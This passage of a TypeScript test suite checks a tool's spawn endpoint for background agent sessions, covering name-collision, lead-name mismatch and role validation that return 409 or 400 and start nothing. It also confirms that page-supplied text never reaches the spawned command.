    const refused = await spawnAsPage(started, { ...valid(), lead: LEAD });
    expect(refused.status).toBe(409);
    expect(refused.json).toEqual({ ok: false, error: 'pitwall can’t name that lead.' });
    const without = await start(fakeRunner(backgrounded()));
    expect((await spawnAsPage(without, { ...valid(), lead: LEAD })).status).toBe(409);
    expect(started.run.calls).toHaveLength(0);
    expect(without.run.calls).toHaveLength(0);
  });

  it('answers 409 and starts nothing when the lead’s name isn’t the one the dialog showed, or comes without it (the review’s F3)', async () => {
    const started = await start(fakeRunner(backgrounded()), { workerBrief: (id) => ({ ok: true, leadId: id, leadName: 'pitwall-test-lead', text: brief }) });
    const renamed = await spawnAsPage(started, { ...valid(), lead: LEAD, leadName: 'pitwall-test-old-name' });
    expect(renamed.status).toBe(409);
    expect(renamed.json).toMatchObject({ ok: false, error: expect.stringContaining('not the name the dialog showed') });
    for (const leadName of [undefined, 42, null]) expect((await spawnAsPage(started, { ...valid(), lead: LEAD, leadName })).status, String(leadName)).toBe(409);
    // Case counts: the name is the paragraph's address as written.
    expect((await spawnAsPage(started, { ...valid(), lead: LEAD, leadName: 'PITWALL-TEST-LEAD' })).status).toBe(409);
    expect(started.run.calls).toHaveLength(0);
    expect((await spawnAsPage(started, { ...valid(), lead: LEAD, leadName: 'pitwall-test-lead' })).status).toBe(201);
    expect(started.run.calls).toHaveLength(1);
  });

  it('answers 409 and starts nothing for a worker named as the lead or a running session, ignoring case (the security review’s F1)', async () => {
    const withRows = Object.assign(fakeIndexer(), { liveRows: () => [agentRow('7a7a7a7a-7a7a-4a7a-8a7a-7a7a7a7a7a7a', { name: 'pitwall-test-row', pid: 4243 })] });
    const started = await start(fakeRunner(backgrounded()), { workerBrief: (id) => ({ ok: true, leadId: id, leadName: 'pitwall-test lead', text: brief }) }, withRows);
    const named = (name: string) => spawnAsPage(started, { ...valid(), name, lead: LEAD, leadName: 'pitwall-test lead' });
    const sameAsLead = await named('pitwall-test lead');
    expect(sameAsLead.status).toBe(409);
    expect(sameAsLead.json).toMatchObject({ ok: false, error: expect.stringContaining('lead’s name') });
    // Case still collides (spawn's own name check refuses a look-alike space or letter with a 400 before this one).
    expect((await named('PITWALL-TEST LEAD')).status).toBe(409);
    // A running session in the listing (the interactive one), and a row with a pid in the last `claude agents --json --all`.
    for (const name of ['pitwall-test-interactive', 'Pitwall-Test-Row']) expect((await named(name)).status, name).toBe(409);
    expect(started.run.calls).toHaveLength(0);
    // A name nothing else has starts; an ended session's name doesn't count, and a plain spawn is never checked.
    expect((await named('pitwall-test-fresh-worker')).status).toBe(201);
    expect((await named('worker-66666666')).status).toBe(201);
    expect((await spawnAsPage(started, { ...valid(), name: 'pitwall-test-interactive' })).status).toBe(201);
  });
});

describe('spawn: New session’s role, Lead (W261)', () => {
  const LEAD = '0a0a0a0a-0a0a-4a0a-8a0a-0a0a0a0a0a0a';

  it('adds the server’s lead paragraph after the prompt and notes the short id its own claude --bg reported, never text from the page', async () => {
    const noted: string[] = [];
    const started = await start(fakeRunner(backgrounded()), { leadStarted: (shortId) => (noted.push(shortId), true) });
    const res = await spawnAsPage(started, { ...valid(), role: 'lead', brief: 'text from the page' });
    expect(res.status).toBe(201);
    expect(started.run.calls[0]?.args.at(-1)).toBe(`Reply with: ready\n\n${LEAD_ROLE_BRIEF}`);
    expect(JSON.stringify(started.run.calls[0]?.args)).not.toContain('text from the page');
    expect(noted).toEqual([(res.json as { shortId: string }).shortId]);
  });

  it('notes nothing for a plain spawn, or one that fails', async () => {
    const noted: string[] = [];
    const plain = await start(fakeRunner(backgrounded()), { leadStarted: (shortId) => (noted.push(shortId), true) });
    expect((await spawnAsPage(plain, valid())).status).toBe(201);
    expect(plain.run.calls[0]?.args.at(-1)).toBe('Reply with: ready');
    const failing = await start(fakeRunner(exited(1, '', 'boom')), { leadStarted: (shortId) => (noted.push(shortId), true) });
    expect((await spawnAsPage(failing, { ...valid(), role: 'lead' })).status).toBe(502);
    expect(noted).toEqual([]);
  });

  it('answers 400 for another role, or a lead that is also a worker, starting nothing', async () => {
    const started = await start(fakeRunner(backgrounded()), { leadStarted: () => true, workerBrief: (id) => ({ ok: true, leadId: id, leadName: 'pitwall-test-lead', text: 'made-up' }) });
    for (const role of ['worker', 'Lead', 42, null, true]) expect((await spawnAsPage(started, { ...valid(), role })).status, String(role)).toBe(400);
    expect((await spawnAsPage(started, { ...valid(), role: 'lead', lead: LEAD, leadName: 'pitwall-test-lead' })).status).toBe(400);
    expect(started.run.calls).toHaveLength(0);
  });
});

